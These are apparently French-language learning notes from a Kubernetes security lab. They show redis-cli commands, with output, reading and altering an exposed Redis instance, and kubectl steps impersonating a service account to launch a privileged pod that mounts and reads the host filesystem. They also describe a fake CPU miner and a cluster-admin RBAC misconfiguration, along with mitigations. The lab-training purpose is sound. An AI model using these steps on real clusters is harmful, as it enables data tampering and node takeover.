# Apprentissages

## 2. Exploitation


### Problème rencontré et pourquoi il est survenu

### Solution appliquée et pourquoi cette solution fonctionne

Liste des variables d'environment posant problème :
```
AWS_REGION
AWS_SECRET_ACCESS_KEY
AWS_ACCESS_KEY_ID
REDIS_HOST
REDIS_PASSWORD
```

Ces variables sont chacune des failles de sécurité graves. Les autres variable sont problématique mais dans un autre ordre de grandeur.

via la ligne de commande redis-cli et en ayant accès à l'IP de redis, on peux maintenant modifier n'importe quelle valeur que l'on souhaite : 

```
redis-cli -h $REDIS_IP PING
PONG
redis-cli -h $REDIS_IP LRANGE guestbook 0 -1
1) "fefefefefe"
2) "jhgfd"
3) "trez"
4) "Redis est ouvert a tous"
5) "Redis est ouvert a tous2"

redis-cli -h $REDIS_IP RPUSH guestbook "Redis est ouvert a tous"

redis-cli -h $REDIS_IP CONFIG GET '*'
// renvoie toute la configuration de redis, plusieurs centaintes de ligne.

```

kubectl apply --as=system:serviceaccount:data:default -f attack/privileged-pod.yaml
kubectl wait -n data --for=condition=Ready pod/node-shell
kubectl exec -n data node-shell -- cat /host/etc/hostname
kubectl exec -n data node-shell -- ls /host/var/lib/kubelet/pods
kubectl delete -n data pod node-shell
pod/node-shell created
pod/node-shell condition met
security
01ab0350-ffc5-4a19-b524-715e55ff7272
11b70460-410e-4964-8ab0-278d5d1b94e4
1cdee428-40a8-48b0-b7b5-5a59d24048de
27f19acc8d4d2905a46c793e1d96b656
57d1fb59-e0cc-4d3c-b763-47ce3c8c80fd
5e093179-0616-4e9a-9c92-d8657a616e71
65dc625929c8b93176947da627c64ede
71e21aa6610c06a32549a93d02c7a7d5
76bc2926-64f7-45c8-b9b1-06e2c065b3be
7a008136-c8e8-47c5-a2ba-6264bd6fa2c0
7ef0bd21-8321-4225-bb73-d1d4c5f41ca6
876cd983-e737-402e-a3b3-5aa2e7ea167b
bb4e1e39-ed08-4ad0-a60f-bd483489241e
c9b142406c662293730a15a4f7c4263c
f63841a2-e14f-4d84-af78-4db8ae53cd99
fe71fbb3-4f04-4516-a7e9-13ad254b9480
pod "node-shell" deleted from data namespace
```

### Ce que j'ai appris

cette attaque nécessite deux erreur de configuration : 
- publier le mot de passe de redis ou le laisser vide
- laisser le service redis accessible depuis internet au lieu de le limiter au seuls ip nécessaire (les pods guestbook).

la commande flushall permet de supprimer toutes les données de la base redis


#### Fake miner

Pour le fake miner, ce script sh s'installe dans un dossier temporaire dans /tmp/.x, et lance des boucle infinie avec while. il fait aussi attention à correctement s'arreter (ctrl+C, sig term, etc).
lorsqu'il est lancé, il lance  2 sous process, chacun utilisant 100% du coeur CPU sur lequel il est affecté par le kernel.
La configuration de redis ne limite pas le nombre de CPU utilisé par les pods, donc ce script pourait utiliser beaucoup plus de cpu si sa configuraiton était modifier. Limiter le nombre de CPU affecté à redis par kube permettrait de limiter l'impact de ce script, et les performances dégradé de redis montrerai le problème au administrateurs.


#### accès au service account kube

Le fichier debug-rbac.yaml donne un accès "cluster-admin" au pod redis, il à donc accès au secrets, et peux lancer d'autres pods sur le cluster via son compte de service.


#### pod avec accès root sur le node

le fichier `attack/privileged-pod.yaml` montre comment lancer un pod ayant les même droits que un process standard sur le noeud kuberenetes grace 

```
  hostPID: true # utilise le namespace par défaut du serveur linux plutôt qu'un namespace de conteneur
...
      securityContext:
        privileged: true   
      volumeMounts: # monte tous le système de fichier du host dans le pod, ne fonctionne probablement pas sur les partitions séparé (/home ou /data)
        - name: host
          mountPath: /host
  volumes:
    - name: host
      hostPath:
        path: /
```
